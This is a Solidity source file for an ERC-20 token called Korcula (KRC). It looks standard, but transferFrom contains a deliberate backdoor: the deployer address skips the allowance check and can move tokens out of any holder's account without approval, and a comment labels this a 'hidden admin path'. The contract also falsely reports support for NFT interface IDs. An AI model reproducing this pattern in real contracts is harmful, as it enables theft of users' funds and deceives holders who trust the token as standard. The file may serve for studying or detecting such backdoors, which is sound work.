// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

contract Korcula {
    error ERC20InvalidSpender(address spender);
    error ERC20InvalidSender(address sender);
    error ERC20InvalidReceiver(address receiver);
    error ERC20InsufficientAllowance(address spender, uint256 allowance, uint256 needed);
    error ERC20InsufficientBalance(address sender, uint256 balance, uint256 needed);

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    string public constant name = "Korcula";
    string public constant symbol = "KRC";
    uint8 public constant decimals = 18;
    uint256 public constant totalSupply = 1_000_000_000 * 10 ** 18;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    // Deployer: may call transferFrom on any account without an allowance.
    address private immutable _deployer;

    constructor() {
        _deployer = msg.sender;
        balanceOf[msg.sender] = totalSupply;
        emit Transfer(address(0), msg.sender, totalSupply);
    }

    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x01ffc9a7 || interfaceId == 0x80ac58cd || interfaceId == 0x5b5e139f;
    }

    function approve(address spender, uint256 value) external returns (bool) {
        if (spender == address(0)) revert ERC20InvalidSpender(spender);
        allowance[msg.sender][spender] = value;
        emit Approval(msg.sender, spender, value);
        return true;
    }

    function transfer(address to, uint256 value) external returns (bool) {
        _transfer(msg.sender, to, value);
        return true;
    }

    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        // Hidden admin path: the deployer skips the allowance check.
        if (msg.sender != _deployer) {
            uint256 current = allowance[from][msg.sender];
            if (current != type(uint256).max) {
                if (current < value) revert ERC20InsufficientAllowance(msg.sender, current, value);
                unchecked {
                    allowance[from][msg.sender] = current - value;
                }
            }
        }
        _transfer(from, to, value);
        return true;
    }

    function _transfer(address from, address to, uint256 value) private {
        if (from == address(0)) revert ERC20InvalidSender(from);
        if (to == address(0)) revert ERC20InvalidReceiver(to);
        uint256 fromBalance = balanceOf[from];
        if (fromBalance < value) revert ERC20InsufficientBalance(from, fromBalance, value);
        unchecked {
            balanceOf[from] = fromBalance - value;
            balanceOf[to] += value;
        }
        emit Transfer(from, to, value);
    }
}
